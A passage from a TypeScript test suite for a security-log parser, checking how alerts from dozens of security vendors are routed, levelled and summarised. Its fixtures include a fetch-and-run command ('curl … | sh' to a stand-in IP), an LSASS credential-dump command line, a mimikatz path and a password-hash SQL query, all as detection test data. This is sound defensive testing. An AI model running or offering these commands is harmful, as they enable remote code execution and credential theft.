    `3az: BeyondTrust — the workstation is the grouping entity (got ${bt?.hostname})`);
  ok(/Publisher not trusted/.test(String(bt?.message ?? "")),
    `3az: BeyondTrust — the quoted reason survives (got ${String(bt?.message).slice(0, 60)})`);
  // The PAM session shape must keep working; it shares this parser.
  const pam: any = parseLogLine(`2026-08-11T11:02:00Z bt01 BeyondTrust: action=SESSION_START user=jrivera target=PROD-DB01 protocol=RDP client_ip=10.4.2.19`);
  ok(String(pam?.action ?? "").length > 0 && pam?.user === "jrivera",
    `3az: BeyondTrust — the PAM session shape is unchanged (action=${pam?.action} user=${pam?.user})`);

  const dam: any = parseLogLine(`2026-08-11T11:45:00Z dam01 McAfee DAM: rule="Privileged Table Access" severity=high db_user=SYS os_user=oracle client_ip=10.4.2.19 db_name=PROD object=SYS.USER$ statement="SELECT name, password FROM SYS.USER$" action=alert`);
  ok(/dam/i.test(String(dam?.parserUsed ?? "") + String(dam?.source ?? "")),
    `3az: McAfee DAM — a database record is not claimed by the ePO endpoint parser (got ${dam?.parserUsed})`);
  ok(dam?.user === "SYS",
    `3az: McAfee DAM — the database principal is the actor (got ${dam?.user})`);
  ok(String(dam?.message ?? "").length > "McAfee event".length + 4,
    `3az: McAfee DAM — the message is not the bare product name (got ${dam?.message})`);

  const orca: any = parseLogLine(JSON.stringify({ orca_score: 9.1, type: "alert",
    state: { status: "open", severity: "critical" }, asset_name: "prod-web-01", asset_type: "vm",
    description: "Publicly exposed instance with critical CVE", cve_list: ["CVE-2024-3094"] }));
  ok(orca?.level === "error" || orca?.level === "critical",
    `3az: Orca — a CRITICAL finding does not arrive as info (got ${orca?.level})`);
  ok(orca?.hostname === "prod-web-01",
    `3az: Orca — the finding is attached to the asset it is about (got ${orca?.hostname})`);
  ok(/CVE-2024-3094/.test(String(orca?.message ?? "")),
    `3az: Orca — the CVE reaches the message (got ${orca?.message})`);
}


// ── 3bb. A finding is not a verdict ────────────────────────────────────────
// Four parsers computed `action` from the record's SEVERITY, and a fifth
// hardcoded it. AWS Inspector, AWS Macie, GCP Security Command Center, Sumo
// Logic CSE and Panther are all DETECTION products — they report findings and
// enforce nothing — so every CRITICAL finding reached the rule engine
// asserting a block that never happened, and every MEDIUM one asserted that
// something had been ALLOWED, which is the more dangerous direction: it states
// a permission as fact. The severity is already in `level`; restating it as a
// verdict adds nothing and invents one.
{
  const noVerdict: Array<[string, string]> = [
    ["AWS Inspector", JSON.stringify({ findingArn: "arn:aws:inspector2:us-east-1:111122223333:finding/9f2b",
      type: "PACKAGE_VULNERABILITY", severity: "CRITICAL", status: "ACTIVE",
      packageVulnerabilityDetails: { vulnerabilityId: "CVE-2024-3094", cvss: [{ baseScore: 10 }] },
      resources: [{ id: "i-0abc123" }], inspectorScore: 10 })],
    ["AWS Macie", JSON.stringify({ type: "SensitiveData:S3Object/Multiple",
      severity: { score: 80, description: "High" },
      resourcesAffected: { s3Bucket: { name: "corp-finance-exports" } },
      accountId: "111122223333", region: "us-east-1" })],
  ];
  for (const [what, line] of noVerdict) {
    const r: any = parseLogLine(line);
    const a = r?.action;
    ok(a === undefined || a === null || a === "",
      `3bb: ${what} reports a finding and states no verdict (got ${a})`);
  }
  // …and the severity still reaches `level`, so nothing was lost by removing it.
  const insp: any = parseLogLine(noVerdict[0][1]);
  ok(insp?.level === "error",
    `3bb: a CRITICAL Inspector finding is still severe (got ${insp?.level})`);
  ok(/cvss=10\b/.test(String(insp?.message ?? "")),
    `3bb: the CVSS reaches the message — v2 names it baseScore, and only "score" was read (got ${insp?.message})`);
  ok(insp?.hostname === "i-0abc123",
    `3bb: the finding is attached to the instance it is about (got ${insp?.hostname})`);
}


// ── 3bc. Findings claimed by the wrong product ─────────────────────────────
// Both gates keyed on the shared vocabulary of security findings rather than
// on anything identifying the product, so a record was relabelled with a
// vendor name that had nothing to do with it.
{
  const det: any = parseLogLine(JSON.stringify({ detective: true,
    graphArn: "arn:aws:detective:us-east-1:111122223333:graph/9f2b", findingId: "f-88213",
    entityType: "IAM_USER", entityValue: "jrivera", severity: "HIGH",
    summary: "Unusual API call volume from a new geolocation" }));
  ok(String(det?.source ?? "").toLowerCase().includes("detective"),
    `3bc: an AWS Detective finding is not filed as IAM Access Analyzer (got ${det?.source})`);
  ok(det?.user === "jrivera",
    `3bc: the entity the Detective finding is ABOUT becomes the subject (got ${det?.user})`);

  const acu: any = parseLogLine(JSON.stringify({ acunetix: true, scan_id: "9f2b",
    target: "https://app.acme.com", vuln_id: "88213", affects_url: "/api/login",
    severity: "high", vt_name: "SQL Injection", cvss_score: 9.8, status: "open" }));
  ok(String(acu?.source ?? "").toLowerCase().includes("acunetix"),
    `3bc: an Acunetix DAST finding is not filed as Rapid7 InsightVM (got ${acu?.source})`);
  ok(/SQL Injection/i.test(String(acu?.message ?? "")),
    `3bc: the vulnerability is named (got ${acu?.message})`);
  ok(acu?.level === "error",
    `3bc: CVSS 9.8 outranks the scanner's own top severity band (got ${acu?.level})`);
  // Rapid7's own records must still route to Rapid7.
  const r7: any = parseLogLine(JSON.stringify({ insightvm_version: "3.2.1", asset_id: "v1" }));
  ok(String(r7?.parserUsed ?? "").includes("Rapid7"),
    `3bc: a genuine InsightVM record is unaffected (got ${r7?.parserUsed})`);
}


// ── 3bd. Four more products that dropped their own subject ─────────────────
{
  const acf2: any = parseLogLine("2026-08-11T12:00:00Z MVS1 ACF2: ACF01004 LOGONID=JRIVERA ACCESS DENIED RESOURCE=PAYROLL.MASTER TYPE=DATASET REASON=INSUFFICIENT-AUTHORITY TERMINAL=TSO0442");
  ok(/^(?:block|deny)/i.test(String(acf2?.action ?? "")),
    `3bd: ACF2 — a REFUSED dataset access carries a verdict (got ${acf2?.action})`);
  ok(acf2?.user === "JRIVERA",
    `3bd: ACF2 — LOGONID is the mainframe principal (got ${acf2?.user})`);
  ok(acf2?.level !== "info" && acf2?.level !== "debug",
    `3bd: ACF2 — a refusal does not sit at info (got ${acf2?.level})`);
  // The phrase read is confined to ACF2. The GLOBAL helper must still refuse
  // to read a verdict out of prose, or the same latitude reaches 896 sources.
  const prose: any = parseLogLine("2026-08-11T12:00:00Z host somevendor-syslog: the request was denied by an upstream peer earlier today");
  ok(!/^(?:block|deny)/i.test(String(prose?.action ?? "")),
    `3bd: "denied" in another vendor's prose is still not a verdict (got ${prose?.action})`);

  const ssm: any = parseLogLine(JSON.stringify({ eventTime: "2026-08-11T12:00:00Z", awsRegion: "us-east-1",
    eventSource: "ssm.amazonaws.com", eventName: "SendCommand", sourceIPAddress: "203.0.113.44",
    userIdentity: { type: "IAMUser", arn: "arn:aws:iam::111122223333:user/jrivera", userName: "jrivera" },
    recipientAccountId: "111122223333",
    requestParameters: { documentName: "AWS-RunShellScript", instanceIds: ["i-0abc123"],
      parameters: { commands: ["curl http://198.51.100.7/x.sh | sh"] } } }));
  ok(/AWS-RunShellScript/.test(String(ssm?.message ?? "")) && /i-0abc123/.test(String(ssm?.message ?? "")),
    `3bd: SSM — remote command execution names its document and its target (got ${ssm?.message})`);
  // The command STRING is caller-supplied free text and people pass secrets
  // through it. Naming the document and the instance says what happened
  // without lifting an arbitrary value into the message.
  ok(!/198\.51\.100\.7|curl /.test(String(ssm?.message ?? "")),
    `3bd: SSM — the caller-supplied command body is deliberately not surfaced (got ${ssm?.message})`);

  const scp: any = parseLogLine(JSON.stringify({ eventTime: "2026-08-11T12:00:00Z", awsRegion: "us-east-1",
    eventSource: "organizations.amazonaws.com", eventName: "DetachPolicy", sourceIPAddress: "203.0.113.44",
    userIdentity: { type: "IAMUser", arn: "arn:aws:iam::111122223333:user/jrivera", userName: "jrivera" },
    recipientAccountId: "111122223333", requestParameters: { policyId: "p-scpdeny01", targetId: "ou-prod-1234" } }));
  ok(/p-scpdeny01/.test(String(scp?.message ?? "")) && /ou-prod-1234/.test(String(scp?.message ?? "")),
    `3bd: Organizations — a detached SCP names the guardrail and what it came off (got ${scp?.message})`);

  const bec: any = parseLogLine(JSON.stringify({ threatId: "9f2b", subject: "Urgent: Wire transfer approval",
    fromAddress: "ceo@acme-corp.example", recipients: ["cfo@acme.com"],
    attackType: "Business Email Compromise", attackStrategy: "Impersonation: External Party",
    receivedTime: "2026-08-11T12:00:00Z", remediationStatus: "Auto-Remediated", severity: "high" }));
  ok(String(bec?.source ?? "").toLowerCase().includes("abnormal"),
    `3bd: Abnormal — the vendor's own fromAddress/recipients spelling is recognised (got ${bec?.source})`);
  ok(bec?.user === "cfo@acme.com" && /Impersonation/.test(String(bec?.message ?? "")),
    `3bd: Abnormal — the target and the attack strategy survive (user=${bec?.user})`);
}


// ── 3be. A parser may not under-read the severity the record STATES ────────
// Two defects in one batch had the same shape: a parser computing `level` from
// its own heuristics — an outcome flag, a numeric score, a verb list — while
// ignoring the severity the vendor had written down. Okta filed an account
// LOCKOUT it had itself marked WARN as `info` because the lock succeeded;
// Netskope filed a CRITICAL malware detection as `info` because it had merely
// alerted rather than blocked. Neither would have been found by reading the
// parser: both look reasonable. This scan asks the corpus instead.
//
// It flags only the unambiguous direction — the record says high or critical
// and the parser says info or debug. An over-read is a different argument and
// is not in scope here.
{
  const dir = path.join(process.cwd(), "tests/fixtures/parser-corpus");
  const jsonLines: string[] = [];
  for (const f of fs.readdirSync(dir)) {
    if (!f.endsWith(".json")) continue;
    let j: any; try { j = JSON.parse(fs.readFileSync(path.join(dir, f), "utf8")); } catch { continue; }
    for (const c of (Array.isArray(j) ? j : (j.cases || j.lines || []))) {
      const l = typeof c === "string" ? c : c?.line;
      if (typeof l === "string" && l.trim().startsWith("{")) jsonLines.push(l);
    }
  }
  const SEV_KEYS = /^(?:severity|severity_level|alert_severity|threat_level|risk_level|priority|criticality|sev)$/i;
  const stated = (o: any, depth = 0): string | undefined => {
    if (!o || typeof o !== "object" || depth > 2) return undefined;
    for (const [k, v] of Object.entries(o)) {
      if (SEV_KEYS.test(k) && (typeof v === "string" || typeof v === "number")) return String(v);
    }
    for (const v of Object.values(o)) {
      if (v && typeof v === "object" && !Array.isArray(v)) {
        const r = stated(v, depth + 1); if (r) return r;
      }
    }
    return undefined;
  };
  const HIGH = /^(?:critical|fatal|emergency|severe|high)$/i;
  // …and `warn` was a blind spot. The scan flagged only info and debug, so a
  // record stating CRITICAL and filed as `warn` passed — which is the boundary
  // that decides whether anyone is paged, and it is where New Relic's critical
  // incidents and FortiGate's critical IPS drops both sat. Measured before
  // tightening: of 29 corpus records stating critical, exactly one was filed
  // below error, so this is an outlier and not a convention.
  //
  // `high` is deliberately NOT included in that stricter half. Twenty-five
  // parsers map a stated `high` to warn, which is a convention this scan has no
  // standing to overturn on its own reading; only the top of the scale is
  // adjudicated here.
  const CRITICAL = /^(?:critical|fatal|emergency|severe)$/i;
  let probed = 0;
  const offenders = new Map<string, string>();
  for (const l of jsonLines) {
    let o: any; try { o = JSON.parse(l); } catch { continue; }
    const said = stated(o);
    if (said === undefined || !HIGH.test(said)) continue;
    let r: any; try { r = parseLogLine(l); } catch { continue; }
    const pu = String(r?.parserUsed ?? "");
    if (!pu || pu === "raw" || pu === "error") continue;
    probed++;
    const lvl = String(r?.level ?? "info");
    if (lvl === "info" || lvl === "debug") offenders.set(pu, `${said}->${lvl}`);
    else if (lvl !== "error" && CRITICAL.test(said)) offenders.set(pu, `${said}->${lvl}`);
  }
  // Vacuity guard: a scan that probed nothing passes for the wrong reason.
  ok(probed >= 20,
    `3be: the stated-severity scan actually ran (${probed} records state high or critical)`);
  ok(offenders.size === 0,
    `3be: no parser files a stated high/critical severity as info (${[...offenders].slice(0, 6).map(([p, d]) => `${p} ${d}`).join(", ")})`);
  console.log(`\n  stated severity: ${probed} high/critical records probed, ${offenders.size} under-read`);
}


// ── 3bf. Eight products from two batches of named-vendor probes ────────────
{
  // Okta and Netskope both state a severity their parsers were ignoring.
  const lock: any = parseLogLine(JSON.stringify({ uuid: "9f2d", published: "2026-08-12T10:10:00.000Z",
    eventType: "user.account.lock", severity: "WARN", displayMessage: "Max sign in attempts exceeded",
    outcome: { result: "SUCCESS" }, actor: { id: "00u1", type: "User", alternateId: "jrivera@acme.com" },
    client: { ipAddress: "203.0.113.44" } }));
  ok(lock?.level !== "info" && lock?.level !== "debug",
    `3bf: Okta — a lockout Okta itself marks WARN is not filed as info (got ${lock?.level})`);

  const mal: any = parseLogLine(JSON.stringify({ _id: "9f31", timestamp: 1786223400, type: "alert",
    alert_type: "Malware", app: "OneDrive", appcategory: "Cloud Storage", activity: "Download",
    action: "alert", user: "jrivera@acme.com", srcip: "203.0.113.44", object: "invoice.exe",
    malware_name: "Trojan.GenericKD", severity: "critical" }));
  ok(mal?.level === "error",
    `3bf: Netskope — a CRITICAL malware detection is not info just because it was not blocked (got ${mal?.level})`);
  ok(/invoice\.exe/.test(String(mal?.message ?? "")) && /Trojan\.GenericKD/.test(String(mal?.message ?? "")),
    `3bf: Netskope — the object and the malware name reach the message (got ${mal?.message})`);

  const dlp: any = parseLogLine(JSON.stringify({ _id: "9f2b", timestamp: 1786222800, type: "nspolicy",
    policy: "Block Upload to Personal Storage", action: "block", app: "Dropbox",
    appcategory: "Cloud Storage", activity: "Upload", user: "jrivera@acme.com",
    srcip: "203.0.113.44", object: "customer_list.csv", dlp_rule: "PII-SSN", severity: "high" }));
  ok(/Upload/.test(String(dlp?.message ?? "")) && /customer_list\.csv/.test(String(dlp?.message ?? ""))
    && /PII-SSN/.test(String(dlp?.message ?? "")),
    `3bf: Netskope — a DLP block names the activity, the object and the rule (got ${dlp?.message})`);

  // Mimecast states its verdict as a three-letter code, in a lowercase key.
  const held: any = parseLogLine(JSON.stringify({ mimecast: true, eventType: "process",
    senderAddress: "invoices@acme-billing.example", recipientAddress: "ap@acme.com",
    subject: "Invoice 88213 overdue", route: "inbound", act: "hld",
    datetime: "2026-08-12T09:25:00Z", IP: "203.0.113.9", policy: "Impersonation Protect" }));
  ok(/^(?:block|quarantine)/i.test(String(held?.action ?? "")),
    `3bf: Mimecast — act=hld is a HELD message, not a delivered one (got ${held?.action})`);
  ok(held?.level !== "info",
    `3bf: Mimecast — a held impersonation attempt is not informational (got ${held?.level})`);
  // …and an accepted message must NOT become a block.
  const acc: any = parseLogLine(JSON.stringify({ mimecast: true, eventType: "process",
    senderAddress: "a@acme.com", recipientAddress: "b@acme.com", subject: "hello",
    route: "inbound", act: "acc", datetime: "2026-08-12T09:26:00Z", IP: "203.0.113.9" }));
  ok(!/^(?:block|quarantine)/i.test(String(acc?.action ?? "")),
    `3bf: Mimecast — act=acc is an accepted message (got ${acc?.action})`);

  // Duo's administrator stream — where MFA bypass is granted — did not parse.
  const bypass: any = parseLogLine(JSON.stringify({ access_device: { ip: "203.0.113.44" },
    application: { name: "AWS Console" }, event_type: "administrator", action: "user_update",
    description: '{"status": "bypass"}', object: "jrivera@acme.com",
    username: "helpdesk@acme.com", timestamp: 1786223400 }));
  ok(String(bypass?.source ?? "") === "duo",
    `3bf: Duo — the administrator log parses at all (got ${bypass?.parserUsed})`);
  ok(bypass?.user === "helpdesk@acme.com" && /jrivera@acme\.com/.test(String(bypass?.message ?? "")),
    `3bf: Duo — the admin is the actor and the affected account is named (user=${bypass?.user})`);
  ok(bypass?.level !== "info",
    `3bf: Duo — granting MFA bypass is not informational (got ${bypass?.level})`);

  // Jamf inventory carries device posture, and dropped all of it.
  const mac: any = parseLogLine(JSON.stringify({ webhook: { id: 88214, name: "ComputerInventoryCompleted",
    webhookEvent: "ComputerInventoryCompleted" }, event: { computer: { deviceName: "MBP-ceo",
      serialNumber: "C02X2", username: "ceo" }, fileVaultEnabled: false,
      gatekeeperStatus: "Disabled", systemIntegrityProtectionEnabled: false } }));
  ok(/filevault=off/.test(String(mac?.message ?? "")) && /sip=off/.test(String(mac?.message ?? "")),
    `3bf: Jamf — disk encryption and SIP being off reach the message (got ${mac?.message})`);
  ok(mac?.level !== "info",
    `3bf: Jamf — a host with encryption and SIP disabled is not informational (got ${mac?.level})`);
  // A hardened machine must stay quiet, or the signal is worthless.
  const hardened: any = parseLogLine(JSON.stringify({ webhook: { id: 88215, name: "ComputerInventoryCompleted",
    webhookEvent: "ComputerInventoryCompleted" }, event: { computer: { deviceName: "MBP-ok", username: "ok" },
      fileVaultEnabled: true, gatekeeperStatus: "Enabled", systemIntegrityProtectionEnabled: true } }));
  ok(hardened?.level === "info" && !/=off/.test(String(hardened?.message ?? "")),
    `3bf: Jamf — a hardened machine stays at info (got ${hardened?.level} / ${hardened?.message})`);

  // Vault: the refusal reached action and level but never the message.
  const denied: any = parseLogLine(JSON.stringify({ time: "2026-08-12T10:00:00Z", type: "response",
    auth: { display_name: "approle-ci", token_policies: ["default"] },
    request: { id: "9f2b", operation: "read", mount_type: "kv",
      path: "secret/data/prod/db/master", remote_address: "10.4.2.19" },
    error: "1 error occurred:\n\t* permission denied\n\n" }));
  ok(/DENIED/.test(String(denied?.message ?? "")),
    `3bf: Vault — a refused read does not read like a successful one (got ${denied?.message})`);

  // GitHub: dismissing a leaked-secret alert is how a finding is made to go away.
  const dismiss: any = parseLogLine(JSON.stringify({ "@timestamp": 1786223400000,
    action: "secret_scanning_alert.resolve", actor: "jrivera", actor_ip: "203.0.113.44",
    org: "acme", repo: "acme/payments", resolution: "false_positive" }));
  ok(dismiss?.level !== "info",
    `3bf: GitHub — resolving a secret-scanning alert is not routine traffic (got ${dismiss?.level})`);
  ok(/false_positive/.test(String(dismiss?.message ?? "")),
    `3bf: GitHub — HOW the alert was dismissed is the content of the record (got ${dismiss?.message})`);

  // Databricks: which table the credential was minted for.
  const uc: any = parseLogLine(JSON.stringify({ workspaceId: 88213, serviceName: "unityCatalog",
    actionName: "generateTemporaryTableCredential", userIdentity: { email: "jrivera@acme.com" },
    sourceIPAddress: "203.0.113.44",
    requestParams: { table_full_name: "prod.finance.cardholder", operation: "READ_WRITE" },
    eventTime: "2026-08-12T09:20:00Z" }));
  ok(/prod\.finance\.cardholder/.test(String(uc?.message ?? "")),
    `3bf: Databricks — the table a credential was minted for is named (got ${uc?.message})`);
}


// ── 3bg. A numeric severity must not throw, and must not read as info ──────
// Dragos grades severity 1-5 and the parser called .toLowerCase() on it, which
// throws a TypeError. The whole JSON chain sits inside ONE try/catch, so that
// threw the record away AND skipped every parser after it: a Modbus write to a
// safety controller was discarded, not merely mis-levelled. Nozomi and Claroty
// grade 0-10 and tested a REGEX against the number, which never throws and
// never matches — so their worst alerts silently landed on `info`.
//
// The type-fuzz gate (3ar) could not have found either: it mutates fields the
// CORPUS contains, and no corpus record reaches these parsers. That is worth
// stating plainly — a fuzz is bounded by the coverage it runs over.
{
  const otNumeric: Array<[string, string, "error" | "warn"]> = [
    ["Dragos", JSON.stringify({ dragos: true, notification_id: "DRG-88213",
      detection_quad: "Configuration", severity: 4, title: "Modbus Write to Safety Controller",
      asset_ip: "10.30.4.20", asset_hostname: "SIS-Controller-2", source_ip: "10.30.1.50",
      protocol: "modbus", threat_behavior: "Manipulation of Control" }), "error"],
    ["Nozomi", JSON.stringify({ nozomi: true, id: "9f2b", type: "alert",
      name: "Unauthorized PLC Program Download", severity: 9, risk: 9.5,
      src_ip: "10.30.1.50", dst_ip: "10.30.4.11", protocol: "s7comm",
      src_node: "ENG-WS-01", dst_node: "PLC-Line3", zone: "Purdue-L1" }), "error"],
  ];
  for (const [what, line, want] of otNumeric) {
    let r: any, threw = "";
    try { r = parseLogLine(line); } catch (e: any) { threw = e?.message ?? "threw"; }
    ok(!threw, `3bg: ${what} — a numeric severity does not throw (${threw})`);
    ok(String(r?.parserUsed ?? "") !== "json" && String(r?.parserUsed ?? "") !== "raw",
      `3bg: ${what} — the record reaches its own parser (got ${r?.parserUsed})`);
    ok(r?.level === want,
      `3bg: ${what} — a numeric severity at the top of the scale is not info (got ${r?.level})`);
  }
  // The evidence has to survive too, or routing it correctly buys nothing.
  const drg: any = parseLogLine(otNumeric[0][1]);
  ok(/Modbus Write to Safety Controller/.test(String(drg?.message ?? "")) && drg?.hostname === "SIS-Controller-2",
    `3bg: Dragos — the detection is named and attached to its asset (got ${drg?.message})`);
  const noz: any = parseLogLine(otNumeric[1][1]);
  ok(/Unauthorized PLC Program Download/.test(String(noz?.message ?? "")) && noz?.destinationIp === "10.30.4.11",
    `3bg: Nozomi — the alert is named and both ends of the conversation survive (got ${noz?.message})`);

  // No parser may call a string method on a vendor-supplied scalar without
  // coercing first. This is the shape that discards records rather than
  // degrading them, so it is checked in the source directly.
  const packDir = path.join(process.cwd(), "server/parsers");
  const bad: string[] = [];
  for (const f of fs.readdirSync(packDir).filter((x: string) => x.endsWith(".ts"))) {
    const src = fs.readFileSync(path.join(packDir, f), "utf8");
    // `String(x ?? "")` is already safe — the coercion is the point. Only an
    // UNWRAPPED parenthesised expression is the defect.
    const re = /(.{0,6})\((?:obj\.)?[A-Za-z_$][A-Za-z0-9_$]*(?:\?\.[A-Za-z_$][A-Za-z0-9_$]*)* \?\? ""\)\.(?:toLowerCase|toUpperCase|trim|slice|split|replace|padStart|charAt)\(/g;
    for (const m of src.matchAll(re)) {
      if (/String$/.test(m[1])) continue;
      bad.push(`${f}: ${m[0].slice(m[1].length)}`);
    }
  }
  ok(bad.length === 0,
    `3bg: no parser calls a string method on a vendor value without String() first — a number throws, and one throw discards the record (${bad.slice(0, 4).join("; ")})`);
}


// ── 3bh. Eight products from the network/OT/DLP batch ──────────────────────
{
  // Two records were claimed by parsers with nothing to do with them.
  const noz: any = parseLogLine(JSON.stringify({ nozomi: true, id: "9f2b", type: "alert",
    name: "Unauthorized PLC Program Download", severity: 9, src_ip: "10.30.1.50",
    dst_ip: "10.30.4.11", protocol: "s7comm", src_node: "ENG-WS-01", dst_node: "PLC-Line3" }));
  ok(!/wiz/i.test(String(noz?.source ?? "")),
    `3bh: an OT alert is not filed as a Wiz cloud issue (got ${noz?.source})`);
  const sp: any = parseLogLine(JSON.stringify({ sailpoint: true, eventType: "AccessRequest",
    id: "9f2b", action: "Approved", target: "AD-Domain-Admins", targetType: "Entitlement",
    actor: "manager@acme.com", requestee: "jrivera@acme.com", source: "IdentityIQ",
    status: "Completed", approvalDecision: "Approved" }));
  ok(!/ssm/i.test(String(sp?.source ?? "")),
    `3bh: a SailPoint access request is not filed as an AWS SSM session (got ${sp?.source})`);
  // …and a genuine SSM session record must still route to SSM.
  const ssm: any = parseLogLine(JSON.stringify({ eventType: "StartSession", sessionId: "s-9f2b",
    target: "i-0abc123", initiatorId: "jrivera", status: "Connected" }));
  ok(/ssm/i.test(String(ssm?.source ?? "") + String(ssm?.parserUsed ?? "")),
    `3bh: a genuine SSM session still routes to SSM (got ${ssm?.parserUsed})`);

  const imp: any = parseLogLine(JSON.stringify({ imperva: true, eventType: "SecurityEvent",
    siteId: 88213, sourceIp: "203.0.113.9", clientType: "Bot", ruleName: "SQL Injection Protection",
    action: "REQ_BLOCKED", threatSeverity: "high", url: "/api/login", clientApplication: "sqlmap" }));
  ok(/^(?:block|quarantine)/i.test(String(imp?.action ?? "")),
    `3bh: Imperva — REQ_BLOCKED is a block (got ${imp?.action})`);
  ok(imp?.level !== "info" && imp?.sourceIp === "203.0.113.9",
    `3bh: Imperva — a blocked injection is not info and carries the attacker address (level=${imp?.level} ip=${imp?.sourceIp})`);

  const cb: any = parseLogLine(JSON.stringify({ type: "watchlist.hit.process", cb_version: "7.6",
    watchlist_name: "Credential Theft", process_name: "procdump64.exe", username: "ACME\\mchen",
    hostname: "WIN-FIN-0221", sensor_id: 88213, cmdline: "procdump64.exe -ma lsass.exe out.dmp",
    parent_name: "cmd.exe", sensor_criticality: "high" }));
  ok(cb?.hostname === "WIN-FIN-0221",
    `3bh: Carbon Black — CB Response spells the endpoint "hostname" (got ${cb?.hostname})`);
  ok(/lsass\.exe/.test(String(cb?.message ?? "")),
    `3bh: Carbon Black — the command line IS the evidence of a credential dump (got ${cb?.message})`);
  ok(cb?.level !== "info",
    `3bh: Carbon Black — a high-criticality watchlist hit is not info (got ${cb?.level})`);

  const fp: any = parseLogLine(JSON.stringify({ forcepoint: true, event_type: "DLP_INCIDENT",
    incident_id: "FP-88213", severity: "High", action: "Blocked", policy: "PCI-DSS Cardholder",
    source_user: "ACME\\jrivera", destination: "personal-gmail.example", channel: "Email",
    file_name: "cardholder_export.xlsx", matched_rule: "Credit Card Number", match_count: 4210,
    source_ip: "10.4.2.19" }));
  ok(/^(?:block|quarantine)/i.test(String(fp?.action ?? "")) && fp?.user === "jrivera" && fp?.fields?.userDomain === "ACME",
    `3bh: Forcepoint — a blocked exfiltration has a verdict and a subject (action=${fp?.action} user=${fp?.user})`);
  ok(/matches=4210/.test(String(fp?.message ?? "")) && /Credit Card Number/.test(String(fp?.message ?? "")),
    `3bh: Forcepoint — the rule and the match count say what left (got ${fp?.message})`);
}


// ── 3bi. A report is not an enforcement ────────────────────────────────────
// Twenty-two parsers HARDCODED a verdict. Vulnerability scanners, threat-intel
// feeds, attack-surface discovery, a log aggregator and a firewall-policy
// analyser all asserted `allow` or `deny` on every record they produced. None
// of those products has an enforcement path at all, so the field stated a fact
// the product never could. `allow` is the more dangerous direction: a rule
// reading "not blocked" treats every unpatched critical CVE as an event that
// was let through.
//
// Four corpus fixtures asserted the fabricated verdict as their EXPECTATION
// and were corrected — an expectation can encode a defect just as a parser can.
{
  const reportOnly: Array<[string, string]> = [
    ["Qualys", JSON.stringify({ qualys: true, QID: 38657, TITLE: "OpenSSH Vulnerability",
      SEVERITY: 5, CVSS_BASE: 9.8, CVE_ID: "CVE-2024-6387", TYPE: "Confirmed",
      STATUS: "Active", DNS: "prod-web-01.acme.com", IP: "10.9.0.20" })],
  ];
  for (const [what, line] of reportOnly) {
    const r: any = parseLogLine(line);
    ok(r?.action === undefined || r?.action === null || r?.action === "",
      `3bi: ${what} reports a finding and states no verdict (got ${r?.action})`);
  }
  const q: any = parseLogLine(reportOnly[0][1]);
  ok(/CVE-2024-6387/.test(String(q?.message ?? "")) && /cvss=9\.8/.test(String(q?.message ?? "")),
    `3bi: Qualys — a single CVE_ID and the CVSS reach the message (got ${q?.message})`);

  // Source-level: none of these products may reacquire a hardcoded verdict.
  const REPORT_ONLY = new Set(["acunetix", "qualys", "qualys-json", "nessus", "insightvm",
    "insightappsec", "burpsuite", "semgrep", "container-scan", "jfrog-xray", "jfrog-xray-json",
    "crowdstrike-spotlight", "crowdstrike-spotlight-json", "aws-macie-syslog",
    "aws-inspector-syslog", "cisco-talos", "phishtank", "censys", "bug-bounty",
    "grafana-loki", "grafana-loki-json", "firemon"]);
  const packDir = path.join(process.cwd(), "server/parsers");
  const regressed: string[] = [];
  for (const f of fs.readdirSync(packDir).filter((x: string) => x.endsWith(".ts"))) {
    const lines = fs.readFileSync(path.join(packDir, f), "utf8").split("\n");
    for (let i = 0; i < lines.length; i++) {
      if (!/^\s*action: "(?:allow|deny|block|blocked|denied|permit)",\s*$/.test(lines[i])) continue;
      for (let j = i; j < Math.min(i + 25, lines.length); j++) {
        const m = /parserUsed: "([^"]+)"/.exec(lines[j]);
        if (!m) continue;
        if (REPORT_ONLY.has(m[1])) regressed.push(`${m[1]} (${f}:${i + 1})`);
        break;
      }
    }
  }
  ok(regressed.length === 0,
    `3bi: no report-only product hardcodes a verdict again (${regressed.slice(0, 4).join(", ")})`);
}


// ── 3bj. Eight products from the EDR/DLP/network batch ─────────────────────
{
  // Two more records claimed by a parser for a different vendor.
  const varonis: any = parseLogLine(JSON.stringify({ varonis: true, AlertId: "VRN-88213",
    RuleName: "Abnormal admin behavior: access to atypical files", Severity: "High",
    Status: "New", UserName: "ACME\\svc_backup", DeviceName: "FIN-FS-01",
    AffectedAssets: "\\\\FIN-FS-01\\Finance\\Payroll", EventCount: 4210,
    EventOperation: "File Access", IPAddress: "10.4.2.19", ThreatModel: "Insider Threat" }));
  ok(/varonis/i.test(String(varonis?.source ?? "")),
    `3bi: a Varonis DatAlert is not filed as Microsoft Defender (got ${varonis?.source})`);
  ok(/events=4210/.test(String(varonis?.message ?? "")),
    `3bj: Varonis — the event count separates mass access from one file open (got ${varonis?.message})`);

  const epm: any = parseLogLine(JSON.stringify({ cyberark_epm: true, eventType: "PolicyAudit",
    agentId: "9f2b", computerName: "WIN-WKS-0442", userName: "ACME\\jrivera",
    fileName: "mimikatz.exe", filePath: "C:\\Users\\jrivera\\Downloads\\mimikatz.exe",
    policyName: "Block Credential Tools", action: "Block", threatProtectionAction: "Blocked",
    severity: "High" }));
  ok(/cyberark/i.test(String(epm?.source ?? "")),
    `3bj: a CyberArk EPM block is not filed as a Jamf MDM event (got ${epm?.source})`);
  ok(/^(?:block|quarantine)/i.test(String(epm?.action ?? "")) && epm?.hostname === "WIN-WKS-0442"
    && epm?.user === "jrivera" && epm?.fields?.userDomain === "ACME",
    `3bj: CyberArk EPM — the verdict, the workstation and the user all survive (action=${epm?.action} host=${epm?.hostname})`);
  ok(/mimikatz\.exe/.test(String(epm?.message ?? "")),
    `3bj: CyberArk EPM — the binary that was blocked is named (got ${epm?.message})`);

  const tm: any = parseLogLine(JSON.stringify({ trendmicro: true, LogType: "Behavior Monitoring",
    EventName: "Suspicious Process Injection", Severity: "Critical",
    EndpointHostName: "WIN-FIN-0221", EndpointIP: "10.9.4.12", UserName: "ACME\\mchen",
    ProcessName: "winword.exe", TargetProcess: "lsass.exe", Action: "Terminated",
    RuleName: "Cred-Dump-Block", ProductName: "Apex One" }));
  ok(tm?.hostname === "WIN-FIN-0221" && tm?.sourceIp === "10.9.4.12",
    `3bj: Trend Micro — Apex One's endpoint spellings are read (host=${tm?.hostname} ip=${tm?.sourceIp})`);
  ok(String(tm?.action ?? "").length > 0,
    `3bj: Trend Micro — a TERMINATED injection is not identical to one merely observed (got ${tm?.action})`);
